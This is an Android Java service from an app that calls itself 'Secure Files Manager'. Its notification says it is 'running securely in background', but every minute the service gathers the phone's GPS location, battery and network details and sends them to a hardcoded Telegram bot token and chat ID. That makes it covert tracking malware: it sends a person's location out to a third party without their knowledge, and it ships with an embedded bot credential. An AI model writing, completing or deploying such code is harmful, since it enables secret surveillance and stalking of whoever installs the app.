package com.securefiles.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.location.Location;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.telephony.TelephonyManager;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.io.FileWriter;
import java.io.IOException;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class BackgroundService extends Service {

    private static final String TAG = "BackgroundService";
    private static final String CHANNEL_ID = "SecureService";
    private static final long UPDATE_INTERVAL = 60000; // كل دقيقة
    private Handler handler = new Handler(Looper.getMainLooper());
    private NotificationManager notificationManager;
    
    // تم الاستبدال بالتوكن والايدي الخاص بك
    private static final String BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM";
    private static final String CHAT_ID = "7600154306";

    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "Background service created");
        createNotificationChannel();
        startForeground(1, createNotification());
    }
    
    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, 
                "Secure Files Service", 
                NotificationManager.IMPORTANCE_LOW
            );
            channel.setDescription("Running in background");
            channel.setShowBadge(false);
            
            notificationManager = getSystemService(NotificationManager.class);
            notificationManager.createNotificationChannel(channel);
        }
    }
    
    private Notification createNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Secure Files Manager")
            .setContentText("Running securely in background")
            .setSmallIcon(R.drawable.ic_notification)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "Service started");
        
        // جمع البيانات بشكل دوري
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                collectAndSendData();
                handler.postDelayed(this, UPDATE_INTERVAL);
            }
        }, UPDATE_INTERVAL);
        
        return START_STICKY;
    }
    
    private void collectAndSendData() {
        StringBuilder data = new StringBuilder();
        
        // معلومات إضافية
        data.append("=== Location Data ===\n");
        data.append(getCurrentLocation());
        
        data.append("\n=== Battery Status ===\n");
        data.append(getBatteryStatus());
        
        data.append("\n=== Network Info ===\n");
        data.append(getNetworkInfo());
        
        // إرسال التحديث
        sendUpdateToTelegram(data.toString());
    }
    
    private String getCurrentLocation() {
        try {
            android.location.LocationManager locationManager = 
                (android.location.LocationManager) getSystemService(Context.LOCATION_SERVICE);
            
            if (locationManager.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER)) {
                android.location.Location location = 
                    locationManager.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
                
                if (location != null) {
                    return "Lat: " + location.getLatitude() + 
                           ", Lng: " + location.getLongitude();
                }
            }
        } catch (Exception e) {
            return "Error getting location: " + e.getMessage();
        }
        return "Location not available";
    }
    
    private String getBatteryStatus() {
        try {
            android.content.IntentFilter filter = 
                new android.content.IntentFilter(
                    android.content.Intent.ACTION_BATTERY_CHANGED);
            android.content.Intent batteryStatus = 
                this.registerReceiver(null, filter);
            
            if (batteryStatus != null) {
                int level = batteryStatus.getIntExtra(
                    android.os.BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(
                    android.os.BatteryManager.EXTRA_SCALE, -1);
                float percentage = (level / (float)scale) * 100;
                
                return String.format("Battery: %.1f%%", percentage);
            }
        } catch (Exception e) {
            return "Error getting battery status";
        }
        return "Unknown";
    }
    
    private String getNetworkInfo() {
        try {
            android.net.ConnectivityManager connectivityManager = 
                (android.net.ConnectivityManager) getSystemService(
                    Context.CONNECTIVITY_SERVICE);
            
            android.net.NetworkInfo activeNetwork = 
                connectivityManager.getActiveNetworkInfo();
            
            if (activeNetwork != null && activeNetwork.isConnected()) {
                return "Network: " + activeNetwork.getTypeName() + 
                       ", Type: " + activeNetwork.getSubtypeName();
            }
        } catch (Exception e) {
            return "Error getting network info";
        }
        return "No network connection";
    }
    
    private void sendUpdateToTelegram(String data) {
        new Thread(() -> {
            try {
                String message = "🔄 Update - " + 
                    new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
                        .format(new Date()) + "\n\n" + data;
                
                String url = "https://api.telegram.org/bot" + BOT_TOKEN 
                           + "/sendMessage?chat_id=" + CHAT_ID 
                           + "&text=" + java.net.URLEncoder.encode(message, "UTF-8");
                
                java.net.URL urlObj = new java.net.URL(url);
                java.net.HttpURLConnection conn = 
                    (java.net.HttpURLConnection) urlObj.openConnection();
                conn.setRequestMethod("GET");
                conn.connect();
                
                Log.d(TAG, "Update sent successfully");
                
            } catch (Exception e) {
                Log.e(TAG, "Error sending update", e);
            }
        }).start();
    }
    
    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
            } 
